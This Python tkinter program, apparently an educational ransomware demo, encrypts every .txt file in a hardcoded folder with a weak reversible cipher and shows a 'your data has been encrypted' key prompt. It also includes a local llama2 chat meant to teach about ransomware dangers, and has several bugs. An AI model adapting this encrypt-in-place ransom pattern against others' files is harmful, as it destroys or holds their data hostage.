import os, sqlite3, random, tkinter as tk
from tkinter import messagebox
from PIL import Image, ImageTk
import tkinter.font as tkFont
from langchain_ollama import OllamaLLM
from langchain_core.prompts import ChatPromptTemplate


class App:
    def __init__(self):

        self.data = sqlite3.Connection("encryptionData.db")
        self.cursor = self.data.cursor()

        self.root = tk.Tk()
        self.root.withdraw()

        self.makeDatabase()
        self.checkFirstRun()

    def makeDatabase(self):

            self.cursor.execute("""
                CREATE TABLE IF NOT EXISTS Data (
                    path VARCHAR,
                    line INT,
                    mult INT,
                    step INT
                );
            """)
            self.cursor.execute("""
                CREATE TABLE IF NOT EXISTS Code (
                    "exists" INT,
                    code VARCHAR
                );
            """)
            self.data.commit

    def checkFirstRun(self):
        self.cursor.execute("SELECT 'exists' FROM Code;")
        exists = self.cursor.fetchone()

        if exists:
            self.home_page()
        else:
            self.firstOpen()

    def saveCode(self):
        code = self.codeEntry.get()
        if not code:
            messagebox.showerror("Error", "Please enter a code")
            return

        self.cursor.execute("""
            INSERT INTO Code ("exists", code)
            VALUES (?, ?);
            """,(1, code)
        )
        self.data.commit()
        self.window.destroy()
        self.mainPage()

    def savePath(self):

        path = self.codeEntry.get()
        if not path:
            messagebox.showerror("Error", "Please enter a code")
            return

        self.data.commit()
        self.window.destroy()
        self.firtOpen2()

    def verifyCode(self):

        enteredCode = self.codeEntry.get()

        self.cursor.execute("SELECT code FROM Code;")
        savedCode = self.cursor.fetchone()

        if not savedCode or enteredCode != savedCode[0]:
            messagebox.showerror("Error", "Incorrect code")
            return

        self.window.destroy()
        self.decrypt()
        self.decrypted()

    def getDirs(self):
        self.paths = []
        for (root, _, files) in os.walk("/Users/tainebudd/Desktop/Files"):
            for filename in files:
                if filename.endswith(".txt"):
                    filePath = os.path.join(root, filename)
                    self.paths.append(filePath)

    def encrypt(self):
        self.getDirs()

        for i in range(len(self.paths)):
            with open(self.paths[i], "r+") as file:

                first = file.readline()
                file.seek(0)

                if first == "üalieuhǔaw4těwthrħarsgņ\n":
                    continue

                content = file.read().splitlines()

                file.seek(0)
                file.truncate()

                file.write("üalieuhǔaw4těwthrħarsgņ\n")

                for o in range(len(content)):

                    chars = list(str(content[o]))
                    mult = random.randint(1,10)
                    step = random.randint(1,5)

                    self.cursor.execute("""
                        INSERT INTO Data (path, line, mult, step)
                        VALUES (?, ?, ?, ?)
                    """, (str(self.paths[i]), str(o), str(mult), str(step)))
                    self.data.commit()

                    encrypted = []

                    for char in chars:
                        encrypted.append(str(ord(char) * mult))
                        mult += step
                    file.write(",".join(encrypted) + "|")

    def decrypt(self):
        self.getDirs()

        for i in range(len(self.paths)):
            lines = []

            with open(self.paths[i], "r+") as file:

                lines = file.readlines()
                lines = lines[1:]
                file.seek(0)
                file.truncate()
                file.writelines(lines)

            with open(self.paths[i], "r+") as file:

                content = file.read().strip()
                if not content:
                    continue

                lines = content.split("|")
                decrypted = []
                lines = [line for line in lines if line]

                for o in range(len(lines)):
                    split = lines[o].split(",")
                    split = [item for item in split if item]
                    if not split:
                        continue

                    self.cursor.execute("""
                        SELECT mult, step FROM Data
                        WHERE path=? AND line=?;
                    """, (self.paths[i], o))
                    fetch = self.cursor.fetchone()

                    if not fetch:
                        continue

                    mult, step = fetch
                    decryptedLine = []

                    for p in range(len(split)):
                        try:
                            decryptedChar = chr(int(int(split[p]) / mult))
                            decryptedLine.append(decryptedChar)
                            mult += step
                        except (ValueError, ZeroDivisionError):
                            continue
                    decrypted.append("".join(decryptedLine))
                file.seek(0)
                file.truncate()
                file.write("\n".join(decrypted))

        os.remove("encryptionData.db")

    def home_page(self):
        self.window = tk.Tk()
        self.window.title("Homepage")
        self.window.configure(bg="#1F1139")
        self.window.geometry("1000x920")
        self.window.minsize(1000, 920)
        self.window.maxsize(1000, 920)

        self.logo = ImageTk.PhotoImage(Image.open("ransomaware-high-resolution-logo.png"))
        self.title_image = tk.Label(self.window, image=self.logo, borderwidth=0).pack()

        self.launch_button = tk.Button(self.root, text = "Launch Encryption", bg = "#1F1139", fg="#02F3E9", font = (tkFont.Font(family = "Audiowide", size = 30, weight = "bold")), command=self.mainPage)

    def mainPage(self):

        self.encrypt()
        self.window = tk.Toplevel(self.root)
        self.window.title("Crypt")
        self.window.geometry("250x130")
        self.window.configure(bg = "#1F1139")
        self.window.resizable(width=False, height=False)

        tk.Label(self.window,
                text = "Your data has been encrypted\nEnter the decryption key",
                bg = "#1F1139", fg = "#02F3E9").pack(fill = "both", pady = 5)

        self.codeEntry = tk.Entry(self.window, bg = "#1F1139", fg = "#02F3E9", justify = "center")
        self.codeEntry.pack(pady = 5)

        tk.Button(self.window, text = "Enter", command = self.verifyCode,
                borderwidth = 2, relief = "flat").pack(pady = 5)

        self.window.protocol("WM_DELETE_WINDOW", self.close)

    def firstOpen(self):

        self.window = tk.Toplevel(self.root)
        self.window.title("Crypt")
        self.window.geometry("250x130")
        self.window.configure(bg = "#1F1139")
        self.window.resizable(width=False, height=False)

        tk.Label(self.window, text = "Enter a decryption key\nIt will be used to decrypt your data",
                bg = "#1F1139", fg = "#02F3E9").pack(fill = "both", pady = 5)

        self.codeEntry = tk.Entry(self.window, bg = "#1F1139", fg = "#02F3E9", justify = "center")
        self.codeEntry.pack(pady = 5)

        tk.Button(self.window, text = "Enter",
                command = self.saveCode,
                borderwidth = 2, relief = "flat").pack(pady = 5)

        self.window.protocol("WM_DELETE_WINDOW", self.close)

    def decrypted(self):

        self.window = tk.Toplevel(self.root)
        self.window.title("Crypt")
        self.window.geometry("250x130")
        self.window.configure(bg = "#1F1139")
        self.window.resizable(width=False, height=False)

        tk.Label(self.window, text = "Your data has been decrypted\nRun the program again to encrypt",
                bg = "#1F1139", fg = "#02F3E9").place(x = 10, y = 60)

        self.window.protocol("WM_DELETE_WINDOW", self.close)

    def close(self):
        self.data.close()
        self.root.destroy()

def chat(user):
    template = """
    Answer the quetion below:

    you are educating people on the dangers of ransomware and the emportance of file safety, be friendly but proseffional and concise (make sure it is less than 200 characters)

    do not mention this part of the instruction, only the question

    Here is the question:

    Question: {question}

    Context: {context}
    """

    context = ""
    model = OllamaLLM(model="llama2")
    prompt = ChatPromptTemplate.from_template(template)
    chain = prompt | model
    result = chain.invoke({"context": context, "question": user})
    context += f"\nUser: {user}\nAI: {result}"
    print(result)
    return result


def launch():
    app = App()
    app.root.mainloop()

def AI():

    AI_window = tk.Toplevel()
    AI_window.title("Helper Chat")
    AI_window.configure(bg="#1F1139")
    AI_window.geometry("1000x800")
    AI_window.resizable(False, False)

    user_frame = tk.Frame(AI_window, bg="#1F1139", height=100)
    user_frame.pack(fill=tk.X, padx=30, pady=30)

    user_frame.columnconfigure(0, weight=1)
    user_frame.columnconfigure(1, weight=2)
    user_frame.columnconfigure(2, weight=1)

    prompt_label = tk.Label(user_frame, text="Enter your query here:", fg="#04C3BD", bg="#1F1139", font=("Audiowide", 20, "bold"))
    prompt_label.grid(column=0, row=0, sticky="w", padx=10)

    prompt_entry = tk.Entry(user_frame, fg="#04C3BD", bg="#381E68", insertbackground="#04C3BD", font=("Audiowide", 20), borderwidth=0)
    prompt_entry.grid(column=1, row=0, sticky="ew", padx=10)
    result = ""
    AI_frame = tk.Frame(AI_window, bg="#1F1139", height=800)
    AI_frame.pack(fill=tk.BOTH, padx=30, pady=30)

    AI_frame.columnconfigure(0, weight=1)
    AI_frame.columnconfigure(1, weight=3)

    AI_label = tk.Label(AI_frame, text="Helper:", fg="#04C3BD", bg="#1F1139", font=("Audiowide", 20, "bold"))
    AI_label.grid(column=0, row=0, sticky="w", padx=10)

    AI_response = tk.Label(AI_frame, text = "", fg="#04C3BD", bg="#381E68", font=("Audiowide", 20), borderwidth=0, wraplength=600,justify="left")
    AI_response.grid(column=1, row=0, sticky="ew", padx=10)

    def send_query():
        response = chat(prompt_entry.get())
        AI_response.config(text=response)
        prompt_entry.delete(0,tk.END)

    send_button = tk.Button(user_frame, relief = "flat", fg="#04C3BD", bg="#381E68", text="Enter", command = send_query)
    send_button.grid(column=2, row=0, padx=30)



window = tk.Tk()
window.title("Homepage")
window.configure(bg="#1F1139")
window.geometry("1000x800")
window.minsize(1000, 800)
window.maxsize(1000, 800)

logo = ImageTk.PhotoImage(Image.open("ransomaware-high-resolution-logo.png").resize((500, 450)))
tk.Label(window, image=logo, borderwidth=0, bg="#1F1139").pack(pady=20)

launch_button = tk.Button(window,text="Launch Encryption",bg="#1F1139",fg="#02F3E9",font=("Audiowide", 30, "bold"), relief="flat",command=launch)
launch_button.pack(pady=30, fill = tk.X, padx=50)

launch_AI = tk.Button(window, text="Talk to Helper", bg="#1F1139", fg="#02F3E9", command = AI, relief="flat", font=("Audiowide", 30, "bold"))
launch_AI.pack(pady=30, fill=tk.X, padx=50)

window.mainloop()
